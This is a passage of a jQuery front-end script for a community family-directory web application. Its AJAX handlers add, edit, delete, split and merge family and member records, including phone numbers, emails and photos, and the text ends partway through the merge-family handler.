function get_all_data()
{
  var params =
          {
          };
  $.ajax(
          {
            type: "POST",
            url: SITE_URL + "fe_darshika/get_all_data",
            data: params,
            cache: false,
            dataType: 'json',
            success: function (response)
            {
              try
              {
                  var status = response.status;
                  var message = response.message;

                  if (status == true)
                  {
                    $('#ddlPFC').empty();
                    $('#ddlPFC').append('<option value="" selected="selected"></option>');

                    $('#ddlFirstName').empty();
                    $('#ddlFirstName').append('<option value="" selected="selected"></option>');

                    $('#ddlMiddleName').empty();
                    $('#ddlMiddleName').append('<option value="" selected="selected"></option>');

                    $('#ddlFamilySurname').empty();
                    $('#ddlFamilySurname').append('<option value="" selected="selected"></option>');

                    $('#ddlVatani').empty();
                    $('#ddlVatani').append('<option value="" selected="selected"></option>');

                    $('#ddlSubCity').empty();
                    $('#ddlSubCity').append('<option value="" selected="selected"></option>');

                    $('#ddlCity').empty();
                    $('#ddlCity').append('<option value="" selected="selected"></option>');

                    $('#ddlCountry').empty();
                    $('#ddlCountry').append('<option value="" selected="selected"></option>');

                    var data = response.pfc_nos;
                    $.each(data, function (index, list) 
                    {
                      $('#ddlPFC').append('<option value = "' + list.id + '">' + list.name + '</option>');
                    });

                    var data = response.first_names;
                    $.each(data, function (index, list) 
                    {
                      $('#ddlFirstName').append('<option value = "' + list.id + '">' + list.name + '</option>');
                    });

                    var data = response.middle_names;
                    $.each(data, function (index, list) 
                    {
                      $('#ddlMiddleName').append('<option value = "' + list.id + '">' + list.name + '</option>');
                    });

                    var data = response.family_surnames;
                    $.each(data, function (index, list) 
                    {
                      $('#ddlFamilySurname').append('<option value = "' + list.id + '">' + list.name + '</option>');
                    });

                    var data = response.vatanis;
                    $.each(data, function (index, list) 
                    {
                      $('#ddlVatani').append('<option value = "' + list.id + '">' + list.name + '</option>');
                    });

                    var data = response.sub_cities;
                    $.each(data, function (index, list) 
                    {
                      $('#ddlSubCity').append('<option value = "' + list.id + '">' + list.name + '</option>');
                    });

                    var data = response.cities;
                    $.each(data, function (index, list) 
                    {
                      $('#ddlCity').append('<option value = "' + list.id + '">' + list.name + '</option>');
                    });

                    var data = response.countries;
                    $.each(data, function (index, list) 
                    {
                      $('#ddlCountry').append('<option value = "' + list.id + '">' + list.name + '</option>');
                    });
                  } 
                  else 
                  {
                    notify_user("error", "Error", response.message);
                  }
              } catch (e)
              {
                var message = "Exception while request. Please try again." + e;
                notify_user("error", "Error", message);
              }
            }
          });
}

function get_data()
{
  var ddlPFC = $('#ddlPFC').val();
  var ddlFirstName = $('#ddlFirstName').val();
  var ddlMiddleName = $('#ddlMiddleName').val();
  var ddlFamilySurname = $('#ddlFamilySurname').val();
  var ddlVatani = $('#ddlVatani').val();
  var ddlSubCity = $('#ddlSubCity').val();
  var ddlCity = $('#ddlCity').val();
  var ddlCountry = $('#ddlCountry').val();

  var params =
          {
            'ddlPFC': ddlPFC,
            'ddlFirstName': ddlFirstName,
            'ddlMiddleName': ddlMiddleName,
            'ddlFamilySurname': ddlFamilySurname,
            'ddlVatani': ddlVatani,
            'ddlSubCity': ddlSubCity,
            'ddlCity': ddlCity,
            'ddlCountry': ddlCountry,
          };
  $.ajax(
          {
            type: "POST",
            url: SITE_URL + "fe_darshika/get_data",
            data: params,
            cache: false,
            dataType: 'json',
            success: function (response)
            {
              try
              {
                  var status = response.status;
                  var message = response.message;

                  if (status == true)
                  {
                    $('#ddlPFC').empty();
                    $('#ddlPFC').append('<option value="" selected="selected"></option>');

                    $('#ddlFirstName').empty();
                    $('#ddlFirstName').append('<option value="" selected="selected"></option>');

                    $('#ddlMiddleName').empty();
                    $('#ddlMiddleName').append('<option value="" selected="selected"></option>');

                    $('#ddlFamilySurname').empty();
                    $('#ddlFamilySurname').append('<option value="" selected="selected"></option>');

                    $('#ddlVatani').empty();
                    $('#ddlVatani').append('<option value="" selected="selected"></option>');

                    $('#ddlSubCity').empty();
                    $('#ddlSubCity').append('<option value="" selected="selected"></option>');

                    $('#ddlCity').empty();
                    $('#ddlCity').append('<option value="" selected="selected"></option>');

                    $('#ddlCountry').empty();
                    $('#ddlCountry').append('<option value="" selected="selected"></option>');

                    var data = response.pfc_nos;
                    $.each(data, function (index, list) 
                    {
                      $('#ddlPFC').append('<option value = "' + list + '">' + list + '</option>');
                    });

                    var data = response.first_names;
                    $.each(data, function (index, list) 
                    {
                      $('#ddlFirstName').append('<option value = "' + list + '">' + list + '</option>');
                    });

                    var data = response.middle_names;
                    $.each(data, function (index, list) 
                    {
                      $('#ddlMiddleName').append('<option value = "' + list + '">' + list + '</option>');
                    });

                    var data = response.family_surnames;
                    $.each(data, function (index, list) 
                    {
                      $('#ddlFamilySurname').append('<option value = "' + list + '">' + list + '</option>');
                    });

                    var data = response.vatanis;
                    $.each(data, function (index, list) 
                    {
                      $('#ddlVatani').append('<option value = "' + list + '">' + list + '</option>');
                    });

                    var data = response.sub_cities;
                    $.each(data, function (index, list) 
                    {
                      $('#ddlSubCity').append('<option value = "' + list + '">' + list + '</option>');
                    });

                    var data = response.cities;
                    $.each(data, function (index, list) 
                    {
                      $('#ddlCity').append('<option value = "' + list + '">' + list + '</option>');
                    });

                    var data = response.countries;
                    $.each(data, function (index, list) 
                    {
                      $('#ddlCountry').append('<option value = "' + list + '">' + list + '</option>');
                    });
                  
                    $('#ddlPFC').val(ddlPFC);
                    $('#ddlFirstName').val(ddlFirstName);
                    $('#ddlMiddleName').val(ddlMiddleName);
                    $('#ddlFamilySurname').val(ddlFamilySurname);
                    $('#ddlVatani').val(ddlVatani);
                    $('#ddlSubCity').val(ddlSubCity);
                    $('#ddlCity').val(ddlCity);
                    $('#ddlCountry').val(ddlCountry);
                  } 
                  else 
                  {
                    notify_user("error", "Error", response.message);
                  }
              } catch (e)
              {
                var message = "Exception while request. Please try again." + e;
                notify_user("error", "Error", message);
              }
            }
          });
}

function show_image(id)
{  
  var value = $('#photo_img_' + id).attr("src");
  $('#img_url').attr("src", value);

  $('#view_image').modal({backdrop: 'static', keyboard: false});
}

$(document).on("click", "#add_landline", function ()
{
  var landline_name = $('#txtLandlineName').val();
  var landline_no = $('#txtLandlineNo').val();

  if (landline_name == '' || landline_no == '')
    return;

  var pfc_no = $(this).attr("data-pfc");
  
  if (confirm('Are you sure you want to do request for adding landline details?'))
  {
    $("#page_loader").addClass("show");
    $("#page_loader").removeClass("hide");

    var params =
            {
              'pfc_no': pfc_no,
              'landline_name': $('#txtLandlineName').val(),
              'landline_no': $('#txtLandlineNo').val()
            };
    $.ajax(
            {
              type: "POST",
              url: SITE_URL + "fe_darshika/add_landline",
              data: params,
              cache: false,
              dataType: 'json',
              success: function (response)
              {
                try
                {
                    $("#page_loader").addClass("hide");
                    $("#page_loader").removeClass("show");

                    var status = response.status;
                    var message = response.message;

                    if (status == true)
                    {
                      notify_user("success", "Success", response.message);
                      location.reload();
                    } 
                    else 
                    {
                      notify_user("error", "Error", response.message);
                      window.location = SITE_URL + "social/darshika";
                    }
                } catch (e)
                {
                  var message = "Exception while request. Please try again." + e;
                  notify_user("error", "Error", message);
                }
              }
            });
  }
});

$(document).on("click", "#add_mobile", function ()
{
  var mobile_name = $('#ddlMobileName').val();
  var mobile_no = $('#txtMobileNo').val();
  var mobile_send_sms = $('#ddlMobileSendSms').val();
  var mobile_whatsapp = $('#ddlMobileWhatsapp').val();

  if (mobile_no == '')
    return;

  var pfc_no = $(this).attr("data-pfc");

  if (confirm('Are you sure you want to do request for adding mobile details?'))
  {
    $("#page_loader").addClass("show");
    $("#page_loader").removeClass("hide");

    var params =
            {
              'pfc_no': pfc_no,
              'mobile_name': $('#ddlMobileName').val(),
              'mobile_no': $('#txtMobileNo').val(),
              'mobile_send_sms': $('#ddlMobileSendSms').val(),
              'mobile_whatsapp': $('#ddlMobileWhatsapp').val()
            };
    $.ajax(
            {
              type: "POST",
              url: SITE_URL + "fe_darshika/add_mobile",
              data: params,
              cache: false,
              dataType: 'json',
              success: function (response)
              {
                try
                {
                    $("#page_loader").addClass("hide");
                    $("#page_loader").removeClass("show");

                    var status = response.status;
                    var message = response.message;

                    if (status == true)
                    {
                      notify_user("success", "Success", response.message);
                      location.reload();
                    } 
                    else 
                    {
                      notify_user("error", "Error", response.message);
                      window.location = SITE_URL + "social/darshika";
                    }
                } catch (e)
                {
                  var message = "Exception while request. Please try again." + e;
                  notify_user("error", "Error", message);
                }
              }
            });
  }
});

$(document).on("click", "#add_email", function ()
{
  var email_name = $('#txtEmailName').val();
  var email_address = $('#txtEmailAddress').val();
  var send_email = $('#ddlSendEmail').val();

  if (email_name == '' || email_address == '')
    return;

  var pfc_no = $(this).attr("data-pfc");

  if (confirm('Are you sure you want to do request for adding email details?'))
  {
    $("#page_loader").addClass("show");
    $("#page_loader").removeClass("hide");

    var params =
            {
              'pfc_no': pfc_no,
              'email_name': $('#txtEmailName').val(),
              'email_address': $('#txtEmailAddress').val(),
              'send_email': $('#ddlSendEmail').val()
            };
    $.ajax(
            {
              type: "POST",
              url: SITE_URL + "fe_darshika/add_email",
              data: params,
              cache: false,
              dataType: 'json',
              success: function (response)
              {
                try
                {
                    $("#page_loader").addClass("hide");
                    $("#page_loader").removeClass("show");

                    var status = response.status;
                    var message = response.message;

                    if (status == true)
                    {
                      notify_user("success", "Success", response.message);
                      location.reload();
                    } 
                    else 
                    {
                      notify_user("error", "Error", response.message);
                      window.location = SITE_URL + "social/darshika";
                    }
                } catch (e)
                {
                  var message = "Exception while request. Please try again." + e;
                  notify_user("error", "Error", message);
                }
              }
            });
  }
});

$(document).on("click", "#del_landline", function ()
{
  var id = $(this).attr("data-id");
  var pfc_no = $(this).attr("data-pfc");

  if (confirm('Are you sure you want to do request for deleting landline details?'))
  {
    $("#page_loader").addClass("show");
    $("#page_loader").removeClass("hide");

    var params =
            {
              'id': id,
              'pfc_no': pfc_no,
              'field_display_name': "Landline Details",
              'field_name': "landline_id"
            };
    $.ajax(
            {
              type: "POST",
              url: SITE_URL + "fe_darshika/delete_request",
              data: params,
              cache: false,
              dataType: 'json',
              success: function (response)
              {
                try
                {
                    $("#page_loader").addClass("hide");
                    $("#page_loader").removeClass("show");

                    var status = response.status;
                    var message = response.message;

                    if (status == true)
                    {
                      notify_user("success", "Success", response.message);
                      location.reload();
                    } 
                    else 
                    {
                      notify_user("error", "Error", response.message);
                      window.location = SITE_URL + "social/darshika";
                    }
                } catch (e)
                {
                  var message = "Exception while request. Please try again." + e;
                  notify_user("error", "Error", message);
                }
              }
            });
  }
});

$(document).on("click", "#del_mobile", function ()
{
  var id = $(this).attr("data-id");
  var pfc_no = $(this).attr("data-pfc");

  if (confirm('Are you sure you want to do request for deleting mobile details?'))
  {
    $("#page_loader").addClass("show");
    $("#page_loader").removeClass("hide");

    var params =
            {
              'id': id,
              'pfc_no': pfc_no,
              'field_display_name': "Mobile Details",
              'field_name': "mobile_id"
            };
    $.ajax(
            {
              type: "POST",
              url: SITE_URL + "fe_darshika/delete_request",
              data: params,
              cache: false,
              dataType: 'json',
              success: function (response)
              {
                try
                {
                    $("#page_loader").addClass("hide");
                    $("#page_loader").removeClass("show");

                    var status = response.status;
                    var message = response.message;

                    if (status == true)
                    {
                      notify_user("success", "Success", response.message);
                      location.reload();
                    } 
                    else 
                    {
                      notify_user("error", "Error", response.message);
                      window.location = SITE_URL + "social/darshika";
                    }
                } catch (e)
                {
                  var message = "Exception while request. Please try again." + e;
                  notify_user("error", "Error", message);
                }
              }
            });
  }
});

$(document).on("click", "#del_email", function ()
{
  var id = $(this).attr("data-id");
  var pfc_no = $(this).attr("data-pfc");

  if (confirm('Are you sure you want to do request for deleting email details?'))
  {
    $("#page_loader").addClass("show");
    $("#page_loader").removeClass("hide");

    var params =
            {
              'id': id,
              'pfc_no': pfc_no,
              'field_display_name': "Email Details",
              'field_name': "email_id"
            };
    $.ajax(
            {
              type: "POST",
              url: SITE_URL + "fe_darshika/delete_request",
              data: params,
              cache: false,
              dataType: 'json',
              success: function (response)
              {
                try
                {
                    $("#page_loader").addClass("hide");
                    $("#page_loader").removeClass("show");

                    var status = response.status;
                    var message = response.message;

                    if (status == true)
                    {
                      notify_user("success", "Success", response.message);
                      location.reload();
                    } 
                    else 
                    {
                      notify_user("error", "Error", response.message);
                      window.location = SITE_URL + "social/darshika";
                    }
                } catch (e)
                {
                  var message = "Exception while request. Please try again." + e;
                  notify_user("error", "Error", message);
                }
              }
            });
  }
});

$(document).on("click", "#add_member", function ()
{
  var pfc_no = $(this).attr("data-pfc");
  
  window.location = SITE_URL + "social/darshika/add_member/" + pfc_no;
});

$(document).on("click", "#edit_member", function ()
{
  var id = $(this).attr("data-id");
  var pfc_no = $(this).attr("data-pfc");

  var params =
        {
          'pfc_no': pfc_no,
          'member_id': id
        };
 $.ajax(
        {
          method: 'POST',
          url: SITE_URL + "fe_darshika/check_member_request",
          data: params,
          cache: false,
          dataType: 'json'
        })
        .done(function (response)
        {
          try
          {
            var status = response.status;
            var message = response.message;
            if (status == true)
            {
              window.location = SITE_URL + "social/darshika/edit_member/" + pfc_no + "/" + id;
            } 
            else 
            {
              notify_user("error", "Error", message);
            }
          } catch (e)
          {
            var message = "Exception while request. Please try again." + e;
            notify_user("error", "Error", message);
          }
        });
});

$('#frm_add_member').on('submit', function (event)
{
  event.preventDefault();

  if (confirm('Are you sure you want to do request for adding new member?'))
  {
    var isChecked = $('#cbNoMobile').is(':checked');    
    if (!isChecked)
    {
      if ($('#txtMobileNumber').val().trim() == '')
      {
        alert('Mobile Number is required.');
        return;
      }
    }

    $("#page_loader").addClass("show");
    $("#page_loader").removeClass("hide");

    var formData = new FormData(this);
    formData.append("pfc_no", $('#pfc_no').val());
    formData.append("txtFirstName", $('#txtFirstName').val());
    formData.append("txtMiddleName", $('#txtMiddleName').val());
    formData.append("txtFamilySurname", $('#txtFamilySurname').val());
    formData.append("ddlRelationWithHead", $('#ddlRelationWithHead').val());
    formData.append("ddlMaritalStatus", $('#ddlMaritalStatus').val());
    formData.append("ddlBloodGroup", $('#ddlBloodGroup').val());
    formData.append("ddlDegree", $('#ddlDegree').val());
    formData.append("txtStudyDetail", $('#txtStudyDetail').val());
    formData.append("txtBirthDate", $('#txtBirthDate').val());
    formData.append("txtMobileNumber", $('#txtMobileNumber').val());
    formData.append("ddlMobileSendSms", $('#ddlMobileSendSms').val());
    formData.append("ddlMobileWhatsapp", $('#ddlMobileWhatsapp').val());
    formData.append("ddlGender", $('#ddlGender').val());
    formData.append("txtPresentActivity", $('#txtPresentActivity').val());
    formData.append("txtFILName", $('#txtFILName').val());
    formData.append("txtFILVatani", $('#txtFILVatani').val());
    formData.append("ddlActive", $('#ddlActive').val());
    formData.append("ddlOrder", $('#ddlOrder').val());
    formData.append("uploadFile", $('#uploadFile').val());

    $.ajax(
            {
              method: 'POST',
              url: SITE_URL + "fe_darshika/save_new_member",
              data: formData,
              processData: false,
              contentType: false,
              cache: false,
              dataType: 'json'
            })
            .done(function (response)
            {
              try
              {
                $("#page_loader").addClass("hide");
                $("#page_loader").removeClass("show");

                var status = response.status;
                var message = response.message;

                if (status == true)
                {
                  notify_user("success", "Success", message);
                  window.location = SITE_URL + "social/darshika/edit_family";
                } else {
                  notify_user("error", "Error", message);
                  window.location = SITE_URL + "social/darshika";
                }
              } catch (e)
              {
                var message = "Exception while request. Please try again." + e;
                notify_user("error", "Error", message);
              }
            });
  }
});

$('#frm_edit_family').on('submit', function (event)
{
  event.preventDefault();

  if (confirm('Are you sure you want to do request for updating family details?'))
  { 
    var arr_mnames = [];
    $('.mname').each(function(){
      arr_mnames.push($(this).val());
    });

    if (arr_mnames.indexOf('Head') === -1)
    {
      alert('Mobile Number of the Head is required.');
      return;
    }

    $("#page_loader").addClass("show");
    $("#page_loader").removeClass("hide");

    var formData = new FormData(this);

    $.ajax(
            {
              method: 'POST',
              url: SITE_URL + "fe_darshika/save_family",
              data: formData,
              processData: false,
              contentType: false,
              cache: false,
              dataType: 'json'
            })
            .done(function (response)
            {
              try
              {
                $("#page_loader").addClass("hide");
                $("#page_loader").removeClass("show");

                var status = response.status;
                var message = response.message;

                if (status == true)
                {
                  notify_user("success", "Success", message);
                  location.reload();
                } else {
                  notify_user("error", "Error", message);
                  window.location = SITE_URL + "social/darshika";
                }
              } catch (e)
              {
                var message = "Exception while request. Please try again." + e;
                notify_user("error", "Error", message);
              }
            });
  }
});

function show_mobile_number(txtMobileNumber, ddlMobileSendSms, ddlMobileWhatsapp)
{
  var isChecked = $('#cbNoMobile').is(':checked');
  if (isChecked)
  {
    $('#' + txtMobileNumber).val('');
    $('#' + ddlMobileSendSms).val(0);
    $('#' + ddlMobileWhatsapp).val(0);

    $('#' + txtMobileNumber).attr('disabled', 'disabled');
    $('#' + ddlMobileSendSms).attr('disabled', 'disabled');
    $('#' + ddlMobileWhatsapp).attr('disabled', 'disabled');
  }
  else
  {
    $('#' + txtMobileNumber).removeAttr('disabled');
    $('#' + ddlMobileSendSms).removeAttr('disabled');
    $('#' + ddlMobileWhatsapp).removeAttr('disabled');
  }
}

$('#frm_edit_member').on('submit', function (event)
{
  event.preventDefault();

  if (confirm('Are you sure you want to do request for updating member details?'))
  {    
    var isChecked = $('#cbNoMobile').is(':checked');    
    if (!isChecked)
    {
      if ($('#txtMobileNumber').val().trim() == '')
      {
        alert('Mobile Number is required.');
        return;
      }
    }

    $("#page_loader").addClass("show");
    $("#page_loader").removeClass("hide");

    var formData = new FormData(this);

    $.ajax(
            {
              method: 'POST',
              url: SITE_URL + "fe_darshika/save_member",
              data: formData,
              processData: false,
              contentType: false,
              cache: false,
              dataType: 'json'
            })
            .done(function (response)
            {
              try
              {
                $("#page_loader").addClass("hide");
                $("#page_loader").removeClass("show");

                var status = response.status;
                var message = response.message;

                if (status == true)
                {
                  notify_user("success", "Success", message);
                } else {
                  notify_user("error", "Error", message);
                }
                window.location = SITE_URL + "social/darshika/edit_family";
              } catch (e)
              {
                var message = "Exception while request. Please try again." + e;
                notify_user("error", "Error", message);
              }
            });
  }
});

function final_submit()
{
  if (confirm('Are you sure you want to do final submit?'))
  {
    var pfc_no = $('#pfc_no').val();

    $("#page_loader").addClass("show");
    $("#page_loader").removeClass("hide");

    var params =
            {
              'pfc_no': pfc_no
            };
    $.ajax(
            {
              type: "POST",
              url: SITE_URL + "fe_darshika/final_submit",
              data: params,
              cache: false,
              dataType: 'json',
              success: function (response)
              {
                try
                {
                    $("#page_loader").addClass("hide");
                    $("#page_loader").removeClass("show");

                    var status = response.status;
                    var message = response.message;

                    if (status == true)
                    {
                      notify_user("success", "Success", response.message);
                      window.location = SITE_URL + "social/darshika";
                    } 
                    else 
                    {
                      notify_user("error", "Error", response.message);
                    }
                } catch (e)
                {
                  var message = "Exception while request. Please try again." + e;
                  notify_user("error", "Error", message);
                }
              }
            });
  }
}

$('#frm_add_family').on('submit', function (event)
{
  event.preventDefault();

  if (confirm('Are you sure you want to do request for adding new family?'))
  {    
    var arr_mnames = [];
    $('.mname').each(function(){
      arr_mnames.push($(this).text());
    });

    if (arr_mnames.indexOf('Head') === -1)
    {
      alert('Mobile Number of the Head is required.');
      return;
    }

    var member_data = read_table_data("dt_new_members", 1);
    if (member_data == '')
    {
      alert('Atleast One Family Member is required.');
      return;
    }

    var arr_relations = [];
    $('.relation').each(function(){
      arr_relations.push($(this).text());
    });

    if (arr_relations.indexOf('Self') === -1)
    {
      alert('Please select atleast one member relation as Self.');
      return;
    }

    var arr_active = [];
    $('.is_active').each(function(){
      arr_active.push($(this).text());
    });

    if (arr_active.indexOf('1') === -1)
    {
      alert('Please select atleast one member as Active.');
      return;
    }

    $("#page_loader").addClass("show");
    $("#page_loader").removeClass("hide");

    var formData = new FormData();
    formData.append("txtFirstName", $('#txtFirstName').val());
    formData.append("txtMiddleName", $('#txtMiddleName').val());
    formData.append("txtGrandFatherName", $('#txtGrandFatherName').val());
    formData.append("txtFamilySurname", $('#txtFamilySurname').val());
    formData.append("txtPostalSurname", $('#txtPostalSurname').val());
    formData.append("ddlVatani", $('#ddlVatani').val());
    formData.append("ddlSampraday", $('#ddlSampraday').val());
    formData.append("ddlGachchh", $('#ddlGachchh').val());
    formData.append("txtAddress1", $('#txtAddress1').val());
    formData.append("txtAddress2", $('#txtAddress2').val());
    formData.append("txtAddress3", $('#txtAddress3').val());
    formData.append("txtSubCity", $('#txtSubCity').val());
    formData.append("txtCity", $('#txtCity').val());
    formData.append("txtState", $('#txtState').val());
    formData.append("txtCountry", $('#txtCountry').val());
    formData.append("txtPincode", $('#txtPincode').val());

    formData.append("landline_data", read_table_data("dt_new_landline_nos", 0));
    formData.append("mobile_data", read_table_data("dt_new_mobile_nos", 0));
    formData.append("email_data", read_table_data("dt_new_emails", 0));
    formData.append("member_data", read_table_data("dt_new_members", 1));

    var total_row = $("#dt_new_members > tbody > tr").length;
    for (var i=1; i<total_row; i++)
    {
      formData.append("file" + i, $('#file' + i).data("file"));
    }

    $.ajax(
            {
              method: 'POST',
              url: SITE_URL + "fe_darshika/save_new_family",
              data: formData,
              processData: false,
              contentType: false,
              cache: false,
              dataType: 'json'
            })
            .done(function (response)
            {
              try
              {
                $("#page_loader").addClass("hide");
                $("#page_loader").removeClass("show");

                var status = response.status;
                var message = response.message;

                if (status == true)
                {
                  notify_user("success", "Success", message);
                  window.location = SITE_URL + "social/darshika";

                } else {
                  notify_user("error", "Error", message);
                }
              } catch (e)
              {
                var message = "Exception while request. Please try again." + e;
                notify_user("error", "Error", message);
              }
            });
  }
});

$(document).on("click", "#add_new_member", function ()
{
  var file_name = "";
  var file_obj = null;

  if ($('#uploadFile').val() != '')
  {
    file_name = $('#uploadFile')[0].files[0]['name'];
    file_obj = $('#uploadFile')[0].files[0];
  }

  var variable1 = $('#txtFirstNameMember').val();
  var variable2 = $('#txtMiddleNameMember').val();
  var variable3 = $('#txtFamilySurnameMember').val();
  var variable4 = $('#ddlRelationWithHead').val();
  var variable5 = $('#ddlMaritalStatus').val();
  var variable6 = $('#ddlBloodGroup').val();
  var variable7 = $('#ddlDegree').val();
  var variable8 = $('#txtStudyDetail').val();
  var variable9 = $('#txtBirthDate').val();
  var variable10 = $('#txtMobileNumber').val();
  var variable11 = $('#ddlMobileSendSmsMember').val();
  var variable12 = $('#ddlMobileWhatsappMember').val();
  var variable13 = $('#ddlGender').val();
  var variable14 = $('#txtPresentActivity').val();
  var variable15 = $('#txtFILName').val();
  var variable16 = $('#txtFILVatani').val();
  var variable17 = $('#ddlActive').val();

  if (variable1 == '')
  {
    alert('First Name is required.');
    return;
  }
  else if (variable2 == '')
  {
    alert('Middle Name is required.');
    return;
  }
  else if (variable3 == '')
  {
    alert('Family Surname is required.');
    return;
  }
  else if (variable4 == '')
  {
    alert('Relation with Head is required.');
    return;
  }
  else if (variable5 == '')
  {
    alert('Marital Status is required.');
    return;
  }
  else if (variable6 == '')
  {
    alert('Blood Group is required.');
    return;
  }
  else if (variable7 == '')
  {
    alert('Degree is required.');
    return;
  }
  else if (variable9 == '')
  {
    alert('Date of Birth is required.');
    return;
  }
  else if (variable13 == '')
  {
    alert('Gender is required.');
    return;
  }
  else if ($('#uploadFile').val() == '')
  {
    alert('Photo is required.');
    return;
  }

  var isChecked = $('#cbNoMobile').is(':checked');
  if (!isChecked)
  {
    if (variable10.trim() == '')
    {
      alert('Mobile Number is required.');
      return;
    }
  }

  var rowCount = $('#dt_new_members > tbody > tr').length;

  $('#dt_new_members > tbody > tr').eq(rowCount - 1).after(
      '<tr>' + 
      '<td>' + '<div id="file' + rowCount + '" >' + file_name + '</div></td>' + 
      '<td>' + variable1 + '</td>' + 
      '<td>' + variable2 + '</td>' +
      '<td>' + variable3 + '</td>' +
      '<td class="relation">' + variable4 + '</td>' +
      '<td>' + variable5 + '</td>' +
      '<td>' + variable6 + '</td>' +
      '<td>' + variable7 + '</td>' +
      '<td>' + variable8 + '</td>' +
      '<td>' + variable9 + '</td>' +
      '<td>' + variable10 + '</td>' +
      '<td>' + variable11 + '</td>' +
      '<td>' + variable12 + '</td>' +
      '<td>' + variable13 + '</td>' +
      '<td>' + variable14 + '</td>' +
      '<td>' + variable15 + '</td>' +
      '<td>' + variable16 + '</td>' +
      '<td class="is_active">' + variable17 + '</td>' +
      '<td><a class = "btn default btn-xs bg-red" id="del_row"><i class="fa fa-trash i_link" title="Delete Member"> Delete</i></a></td>' +
      '</tr>');

  $("#file" + rowCount).data("file",file_obj);

  $('#uploadFile').val("");
  $('#txtFirstNameMember').val("");
  $('#txtMiddleNameMember').val("");
  $('#txtFamilySurnameMember').val("");
  $('#ddlRelationWithHead').val("");
  $('#ddlMaritalStatus').val("");
  $('#ddlBloodGroup').val("");
  $('#ddlDegree').val("");
  $('#txtStudyDetail').val("");
  $('#txtBirthDate').val("");
  $('#txtMobileNumber').val("");
  $('#ddlMobileSendSmsMember').val("0");
  $('#ddlMobileWhatsappMember').val("0");
  $('#ddlGender').val("");
  $('#txtPresentActivity').val("");
  $('#txtFILName').val("");
  $('#txtFILVatani').val("");
  $('#ddlActive').val("0");
});


$(document).on("click", "#add_new_landline", function ()
{
  var landline_name = $('#txtLandlineName').val();
  var landline_no = $('#txtLandlineNo').val();

  if (landline_name == '' || landline_no == '')
    return;

  var rowCount = $('#dt_new_landline_nos > tbody > tr').length;

  $('#dt_new_landline_nos > tbody > tr').eq(rowCount - 1).after(
      '<tr>' + 
      '<td>' + landline_name + '</td>' + 
      '<td>' + landline_no + '</td>' +
      '<td><a class = "btn btn-xs" style="background: red; color: white;" id="del_row"> Delete</a></td>' +
      '</tr>');  

  $('#txtLandlineName').val("");
  $('#txtLandlineNo').val("");
});

$(document).on("click", "#add_new_mobile", function ()
{
  var mobile_no = $('#txtMobileNo').val();
  if (mobile_no == '')
    return;

  var rowCount = $('#dt_new_mobile_nos > tbody > tr').length;

  $('#dt_new_mobile_nos > tbody > tr').eq(rowCount - 1).after(
      '<tr>' + 
      '<td class="mname">' + $('#ddlMobileName option:selected').text() + '</td>' + 
      '<td>' + mobile_no + '</td>' +
      '<td>' + $('#ddlMobileSendSms option:selected').text() + '</td>' +
      '<td>' + $('#ddlMobileWhatsapp option:selected').text() + '</td>' +
      '<td><a class = "btn btn-xs" style="background: red; color: white;" id="del_row"> Delete</a></td>' +
      '</tr>');  

  $('#txtMobileNo').val("");
  $('#ddlMobileSendSms').val("0");
  $('#ddlMobileWhatsapp').val("0");
});

$(document).on("click", "#add_new_email", function ()
{
  var email_name = $('#txtEmailName').val();
  var email_address = $('#txtEmailAddress').val();

  if (email_name == '' || email_address == '')
    return;

  var rowCount = $('#dt_new_emails > tbody > tr').length;

  $('#dt_new_emails > tbody > tr').eq(rowCount - 1).after(
      '<tr>' + 
      '<td>' + email_name + '</td>' + 
      '<td>' + email_address + '</td>' +
      '<td>' + $('#ddlSendEmail option:selected').text() + '</td>' +
      '<td><a class = "btn btn-xs" style="background: red; color: white;" id="del_row"> Delete</a></td>' +
      '</tr>');  

  $('#txtEmailName').val("");
  $('#txtEmailAddress').val("");
  $('#ddlSendEmail').val("0");
});

$(document).on("click", "#del_row", function ()
{
  if (confirm('Are you sure you want to delete?'))
  {
    $(this).closest("tr").remove();
  }
});

$('#select_all').on('click', function(){
  // Check/uncheck all checkboxes in the table
  var rows = table.rows({ 'search': 'applied' }).nodes();
  $('input[type="checkbox"]', rows).prop('checked', this.checked);
});

  // Handle click on checkbox to set state of "Select all" control
$('#dt_members tbody').on('change', 'input[type="checkbox"]', function(){
  // If checkbox is not checked
  if(!this.checked){
    var el = $('#select_all').get(0);
    // If "Select all" control is checked and has 'indeterminate' property
    if(el && el.checked && ('indeterminate' in el)){
      // Set visual state of "Select all" control 
      // as 'indeterminate'
      el.indeterminate = true;
    }
  }
  
});

function get_head_details()
{
  var ddlFirstName = $('#ddlFirstName').val();
  var middle_name = $('#ddlMiddleName option[value=' + ddlFirstName + ']').text();
  var family_surname = $('#ddlFamilySurname option[value=' + ddlFirstName + ']').text();

  $('#txtMiddleName').val(middle_name);
  $('#txtFamilySurname').val(family_surname);
  $('#ddlRelationWithHead' + ddlFirstName).val('Self');

  var mobile_name = $('#mobile_name option[value=' + ddlFirstName + ']').text();
  var mobile_no = $('#mobile_number option[value=' + ddlFirstName + ']').text();
  var mobile_send_sms = $('#mobile_send_sms option[value=' + ddlFirstName + ']').text();
  var mobile_whatsapp = $('#mobile_whatsapp option[value=' + ddlFirstName + ']').text();

  if (mobile_name == '' || mobile_no == '')
    return;

  var rowCount = $('#dt_new_mobile_nos > tbody > tr').length;

  if (rowCount > 1)
  {
    $('#dt_new_mobile_nos > tbody > tr').eq(rowCount - 1).remove();
    rowCount -= 1;
  }

  $('#dt_new_mobile_nos > tbody > tr').eq(rowCount - 1).after(
      '<tr>' + 
      '<td class="mname">' + mobile_name + '</td>' + 
      '<td>' + mobile_no + '</td>' +
      '<td>' + mobile_send_sms + '</td>' +
      '<td>' + mobile_whatsapp + '</td>' +
      '<td><a class = "btn btn-xs" style="background: red; color: white;" id="del_row"> Delete</a></td>' +
      '</tr>'); 
}

$('#frm_split_family').on('submit', function (event)
{
  event.preventDefault();

  var pfc_no = $('#pfc_no').val();

  var selected_ids = new Array(); 
  $("input[name='id[]']:checked").each(function () {
     selected_ids.push($(this).val());
  });

  var ids = selected_ids.toString().replaceAll(",", "|");

  if (confirm('Are you sure you want to split ' + pfc_no + ' ?'))
  {    
    window.location = SITE_URL + "social/darshika/add_split_family/" + pfc_no + "/" + encodeURIComponent(ids);
  }
});

$('#frm_merge_family').on('submit', function (event)
{
  event.preventDefault();

  var src_pfc_no = $('#src_pfc_no').val();
  var dest_pfc_no = $('#dest_pfc_no').val();

  if (confirm('Are you sure you want to merge ' + src_pfc_no + ' to ' + dest_pfc_no + ' ?'))
  {    
